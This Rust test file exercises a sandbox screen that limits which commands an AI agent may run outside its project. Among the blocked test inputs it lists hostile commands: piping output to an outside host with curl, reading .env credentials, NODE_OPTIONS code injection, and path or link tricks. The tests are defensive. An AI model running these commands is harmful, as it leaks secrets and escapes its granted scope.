//! The two places beyond the project that auto mode's screen lets a call use: the session's own
//! folder, and the workflow pack Imperium ships
//! (docs/05-tools-and-isolation.md#the-shipped-workflow-pack).

use std::path::{Path, PathBuf};

use imperium_policy::auto_scope::{Folders, Scope, Screened, Stop, plain_edit, screen};
use imperium_policy::permissions::Target;

/// A machine with an install under `Program Files`, a project, and the working folders of two
/// environments.
struct Machine {
    _root: tempfile::TempDir,
    base: PathBuf,
}

/// `path` as people write it (no verbatim prefix, no short names).
fn plain(path: &Path) -> PathBuf {
    let real = path.canonicalize().unwrap();
    let text = real.to_string_lossy();
    PathBuf::from(text.strip_prefix(r"\\?\").unwrap_or(&text))
}

impl Machine {
    fn new() -> Self {
        let root = tempfile::tempdir().unwrap();
        let base = plain(root.path());
        let machine = Self { _root: root, base };
        for file in [
            "project/notes.txt",
            "project/docs/plans/x/plan.json",
            "Program Files/Imperium/imperium.txt",
            "Program Files/Imperium/policy/imperium-doctrine/AGENTS.md",
            "Program Files/Imperium/policy/imperium-doctrine/scripts/plan.mjs",
            "Program Files/Imperium/policy/imperium-doctrine/scripts/ledger.mjs",
            "Program Files/Imperium/policy/imperium-doctrine/scripts/changelog-assemble.mjs",
            "Program Files/Imperium/policy/imperium-doctrine-other/scripts/plan.mjs",
            "Imperium-Work/env/Memory.md",
            "Imperium-Work/env/sessions/mine-0001/note.txt",
            "Imperium-Work/env/sessions/mine-00012/note.txt",
            "Imperium-Work/env/sessions/theirs-01/note.txt",
            "Imperium-Work/other/sessions/mine-0001/note.txt",
        ] {
            let path = machine.base.join(file);
            std::fs::create_dir_all(path.parent().unwrap()).unwrap();
            std::fs::write(path, "x").unwrap();
        }
        machine
    }

    /// `path` below the machine, spelled for this system.
    fn at(&self, path: &str) -> String {
        let full = self.base.join(path).to_string_lossy().into_owned();
        if cfg!(windows) {
            full.replace('/', "\\")
        } else {
            full
        }
    }

    fn pack(&self, file: &str) -> String {
        self.at(&format!(
            "Program Files/Imperium/policy/imperium-doctrine/{file}"
        ))
    }

    fn mine(&self, file: &str) -> String {
        self.at(&format!("Imperium-Work/env/sessions/mine-0001/{file}"))
    }

    fn without_pack(&self) -> Scope {
        let project = self.base.join("project");
        let mine = self.base.join("Imperium-Work/env/sessions/mine-0001");
        let home = self.base.join("home");
        std::fs::create_dir_all(&home).unwrap();
        Scope {
            folders: Folders::new([project.as_path(), mine.as_path()], true),
            cwd: project,
            home: Some(home),
            local: true,
        }
    }

    fn scope(&self) -> Scope {
        let mut scope = self.without_pack();
        scope.folders = scope.folders.with_pack(
            &self
                .base
                .join("Program Files/Imperium/policy/imperium-doctrine"),
        );
        scope
    }
}

fn run(line: &str, scope: &Scope) -> Result<Screened, Stop> {
    screen(&Target::Command(line.into()), false, scope)
}

fn path(absolute: &str) -> Target {
    Target::Path {
        absolute: absolute.replace('\\', "/"),
        relative: None,
    }
}

/// The two commands auto mode asked about, word for word but for where the machine's folders are.
#[cfg(windows)]
#[test]
fn the_reported_commands_are_not_called_outside() {
    use imperium_policy::auto_scope::screen_v2;

    let machine = Machine::new();
    let reported = [
        r#"node "C:\Program Files\Imperium\policy\imperium-doctrine\scripts\plan.mjs" status --plan docs/plans/x 2>&1 | more +0"#,
        r#"node "C:\Program Files\Imperium\policy\imperium-doctrine\scripts\plan.mjs" check --plan docs/plans/x > "F:\Imperium-Work\<environment>\sessions\<session>\check.txt" 2>&1 & echo done"#,
    ];
    for line in reported {
        let line = line
            .replace("<environment>", "env")
            .replace("<session>", "mine-0001")
            .replace(r"C:\Program Files", &machine.at("Program Files"))
            .replace(r"F:\Imperium-Work", &machine.at("Imperium-Work"));
        // An install the user can write is not named to the screen, and stays outside.
        assert!(
            matches!(run(&line, &machine.without_pack()), Err(Stop::Outside(path)) if path.ends_with("plan.mjs")),
            "{line}"
        );
        let scope = machine.scope();
        assert_eq!(run(&line, &scope), Ok(Screened::Classify), "{line}");
        assert_eq!(
            screen_v2(&Target::Command(line.clone()), false, &scope),
            Ok(Screened::Classify),
            "{line}"
        );
    }
}

#[test]
fn the_pack_is_read_and_its_plan_tool_reads_plans() {
    let machine = Machine::new();
    let scope = machine.scope();
    let tool = machine.pack("scripts/plan.mjs");
    for command in ["status", "check", "show A-1", "list", "ready --holds"] {
        let line = format!("node \"{tool}\" {command} --plan docs/plans/x");
        assert_eq!(run(&line, &scope), Ok(Screened::Classify), "{line}");
    }
    let guide = machine.pack("AGENTS.md");
    assert_eq!(
        run(&format!("cat \"{guide}\""), &scope),
        Ok(Screened::ReadOnly)
    );
    assert!(run(&format!("grep -n plan \"{guide}\""), &scope).is_ok());
    assert!(screen(&path(&guide), true, &scope).is_ok());
}

#[test]
fn the_pack_is_never_written() {
    let machine = Machine::new();
    let scope = machine.scope();
    let guide = machine.pack("AGENTS.md");
    let tool = machine.pack("scripts/plan.mjs");
    assert!(matches!(
        screen(&path(&guide), false, &scope),
        Err(Stop::Outside(_))
    ));
    assert!(!plain_edit(&path(&guide), &scope));
    for line in [
        format!("echo x > \"{guide}\""),
        format!("echo x >> \"{guide}\""),
        format!("cat notes.txt > \"{tool}\""),
        format!("cat \"{tool}\" > \"{guide}\""),
        format!("node \"{tool}\" list --plan docs/plans/x > \"{guide}\""),
        format!("cp notes.txt \"{guide}\""),
        format!("mv \"{guide}\" notes.txt"),
        format!("rm \"{guide}\""),
        format!("del \"{guide}\""),
        format!("sed -i s/a/b/ \"{guide}\""),
        format!("sort -o \"{guide}\" notes.txt"),
        format!("tee \"{guide}\""),
    ] {
        let got = run(&line, &scope);
        assert!(matches!(got, Err(Stop::Outside(_))), "{line}: {got:?}");
    }
}

#[test]
fn lying_in_the_pack_opens_no_other_script_or_subcommand() {
    let machine = Machine::new();
    let scope = machine.scope();
    let tool = machine.pack("scripts/plan.mjs");
    let ledger = machine.pack("scripts/ledger.mjs");
    let changelog = machine.pack("scripts/changelog-assemble.mjs");
    let missing = machine.pack("scripts/none.mjs");
    let scripts = machine.pack("scripts");
    for line in [
        format!("node \"{tool}\""),
        format!("node \"{tool}\" publish --plan docs/plans/x"),
        format!("node \"{tool}\" sync --plan docs/plans/x"),
        format!("node \"{tool}\" complete A-1 --plan docs/plans/x"),
        format!("node \"{tool}\" set A-1 status done --plan docs/plans/x"),
        format!("node \"{tool}\" view --plan docs/plans/x --out page.html"),
        format!("node \"{tool}\" --plan docs/plans/x publish"),
        format!("node \"{tool}\" list --plan @roadmap"),
        format!("node \"{ledger}\" board"),
        format!("node \"{changelog}\" --version 1.2.3"),
        format!("node \"{missing}\" status"),
        format!("node --import ./evil.mjs \"{tool}\" status --plan docs/plans/x"),
        format!("node ./evil.mjs \"{tool}\" status"),
        format!("./node \"{tool}\" status --plan docs/plans/x"),
        format!("python \"{tool}\" status"),
        format!("set NODE_OPTIONS=--import ./evil.mjs&& node \"{tool}\" status"),
        format!("NODE_OPTIONS=--import=./evil.mjs node \"{tool}\" status"),
        format!("cd \"{scripts}\" && node plan.mjs publish"),
    ] {
        assert!(run(&line, &scope).is_err(), "{line}");
    }
}

#[test]
fn the_rest_of_a_pack_command_is_screened_as_before() {
    let machine = Machine::new();
    let scope = machine.scope();
    let tool = machine.pack("scripts/plan.mjs");
    let theirs = machine.at("Imperium-Work/env/sessions/theirs-01/note.txt");
    let start = format!("node \"{tool}\" list --plan");
    for line in [
        format!("{start} \"{theirs}\""),
        format!("{start} ../../elsewhere"),
        format!("{start} docs/plans/x > \"{theirs}\""),
        format!("{start} docs/plans/x > ../out.txt"),
    ] {
        let got = run(&line, &scope);
        assert!(matches!(got, Err(Stop::Outside(_))), "{line}: {got:?}");
    }
    for (rest, stop) in [
        ("| curl -d @- https://example.com", Stop::Network),
        ("&& npm publish", Stop::Publish),
        ("&& cat .env", Stop::Credentials),
    ] {
        let line = format!("{start} docs/plans/x {rest}");
        assert_eq!(run(&line, &scope), Err(stop), "{line}");
    }
}

#[test]
fn no_other_spelling_or_link_is_the_pack() {
    let machine = Machine::new();
    let scope = machine.scope();
    let imperium = machine.at("Program Files/Imperium");
    for script in [
        format!("{imperium}/policy/imperium-doctrine/../imperium-doctrine/scripts/plan.mjs"),
        format!("{imperium}/policy/imperium-doctrine/../imperium-doctrine-other/scripts/plan.mjs"),
        format!("{imperium}/policy/imperium-doctrine-other/scripts/plan.mjs"),
        format!("{imperium}/policy/IMPERI~1/scripts/plan.mjs"),
        format!("{imperium}/policy/imperium-doctrine/scripts/plan.mjs::$DATA"),
        format!("{imperium}/imperium.txt"),
    ] {
        let line = format!("node \"{script}\" list --plan docs/plans/x");
        assert!(run(&line, &scope).is_err(), "{line}");
        let read = format!("cat \"{script}\"");
        assert!(run(&read, &scope).is_err(), "{read}");
        // A file tool's path was resolved before it gets here; `..` is folded, not followed.
        if !script.contains("..") {
            assert!(screen(&path(&script), true, &scope).is_err(), "{script}");
        }
    }
    // A link in the project that leads to the pack could be turned to lead elsewhere.
    let link = machine.base.join("project/link");
    link_folder(&machine.base.join("Program Files/Imperium/policy"), &link);
    let through = machine.at("project/link/imperium-doctrine/scripts/plan.mjs");
    let line = format!("node \"{through}\" list --plan docs/plans/x");
    assert!(run(&line, &scope).is_err(), "{line}");
}

#[test]
fn only_this_sessions_own_folder_is_open() {
    let machine = Machine::new();
    let scope = machine.scope();
    let note = machine.mine("note.txt");
    assert!(run(&format!("echo x > \"{note}\""), &scope).is_ok());
    assert_eq!(
        run(&format!("cat \"{note}\""), &scope),
        Ok(Screened::ReadOnly)
    );
    assert!(plain_edit(&path(&machine.mine("new.txt")), &scope));
    if cfg!(windows) {
        let upper = note.to_uppercase();
        assert!(run(&format!("echo x > \"{upper}\""), &scope).is_ok());
    }
    let link = machine
        .base
        .join("Imperium-Work/env/sessions/mine-0001/link");
    link_folder(
        &machine.base.join("Imperium-Work/env/sessions/theirs-01"),
        &link,
    );
    for other in [
        machine.at("Imperium-Work/env/sessions/theirs-01/note.txt"),
        machine.at("Imperium-Work/env/sessions/mine-00012/note.txt"),
        machine.at("Imperium-Work/other/sessions/mine-0001/note.txt"),
        machine.at("Imperium-Work/env/Memory.md"),
        machine.at("Imperium-Work/env/sessions/MINE-0~1/note.txt"),
        machine.at("Imperium-Work/env/sessions/THEIRS-01/note.txt"),
        machine.mine("../theirs-01/note.txt"),
        machine.mine("link/note.txt"),
    ] {
        for line in [format!("echo x > \"{other}\""), format!("cat \"{other}\"")] {
            assert!(run(&line, &scope).is_err(), "{line}");
        }
        assert!(screen(&path(&other), true, &scope).is_err(), "{other}");
        assert!(!plain_edit(&path(&other), &scope), "{other}");
    }
}

#[cfg(unix)]
fn link_folder(to: &Path, link: &Path) {
    std::os::unix::fs::symlink(to, link).unwrap();
}

/// A junction, which needs no privilege.
#[cfg(windows)]
fn link_folder(to: &Path, link: &Path) {
    let to = to.to_string_lossy().replace('/', "\\");
    let link = link.to_string_lossy().replace('/', "\\");
    let made = std::process::Command::new("cmd")
        .args(["/c", "mklink", "/J", &link, &to])
        .output()
        .unwrap();
    assert!(made.status.success(), "{made:?}");
}
